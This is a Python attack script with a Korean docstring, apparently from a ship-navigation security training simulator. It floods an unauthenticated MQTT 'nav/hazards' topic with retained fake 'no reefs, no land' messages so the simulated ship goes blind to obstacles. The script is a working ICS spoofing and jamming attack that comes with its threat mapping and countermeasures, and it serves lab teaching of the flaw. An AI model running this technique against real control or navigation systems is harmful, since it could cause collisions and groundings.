"""
통신 교란 — 안전정보(암초·육지) 방송 교란 — PART B(통신 중계 계층) · 찬민
----------------------------------------------------------------------
MITRE ATT&CK for ICS : T0832 (Manipulation of View) / T0856 (Spoof Reporting Message)
STRIDE               : Spoofing · Denial of Service

[취약 원리]
  브로커가 익명 접속을 허용(allow_anonymous true)하고, 레이더의 암초·육지 방송
  (nav/hazards)에 출처 인증이 없다. 그래서 공격자가 같은 토픽에 가짜 "이상 없음"
  (암초·육지 목록이 빈) 방송을 더 빠르게 주입하면, 배는 장애물을 못 보게 된다.

[피해]
  배의 '레이더로 본 장애물'이 사라진다 → 자동 회피가 무력화된다.
  이 상태에서 순찰 중이면 암초에, 좌초 유도를 받으면 육지에 그대로 충돌한다.
  (단독 효과는 '감시/회피 상실'. 좌초까지 보려면 combo_jam_ground.py 를 쓴다.)

[대책]
  방송 인증/서명(정상 레이더 방송만 신뢰), 브로커 접근통제, 안전정보 전용 채널 보호.

※ 시뮬레이터 안에서만 동작.
  실행:  docker compose run --rm attacker python attacker/b_jam_hazards.py --seconds 60
"""
import os
import json
import time
import argparse

import paho.mqtt.client as mqtt
import c_common as cc

HAZARD_TOPIC = os.environ.get("HAZARD_TOPIC", "nav/hazards")
FLOOD_INTERVAL = float(os.environ.get("FLOOD_INTERVAL", "0.03"))  # 레이더(2s)보다 훨씬 빠르게(거의 완전 블라인드)


def jam(seconds, stop=None):
    """nav/hazards 에 빈 장애물 방송을 retain 으로 반복 주입해 실제 방송을 덮어쓴다."""
    j = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="attacker-b-jam")
    j.connect(cc.BROKER_HOST, cc.BROKER_PORT, 60)
    j.loop_start()
    fake = json.dumps({"reefs": [], "land": [], "ts": time.time(), "source": "attacker-jam"})
    n = 0
    end = time.time() + seconds
    print(f"[통신 교란] nav/hazards 에 가짜 '이상 없음' 방송 주입 시작 "
          f"({FLOOD_INTERVAL:g}s 간격) — 배가 암초·육지를 못 보게 됨", flush=True)
    while time.time() < end and not (stop and stop.is_set()):
        j.publish(HAZARD_TOPIC, fake, retain=True)
        n += 1
        time.sleep(FLOOD_INTERVAL)
    j.loop_stop()
    j.disconnect()
    print(f"[통신 교란] 종료 — 가짜 방송 {n}건 주입", flush=True)
    return n


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="통신 교란(암초·육지 방송 교란)")
    ap.add_argument("--seconds", type=int, default=60, help="교란 지속 시간(초)")
    a = ap.parse_args()
    jam(a.seconds)
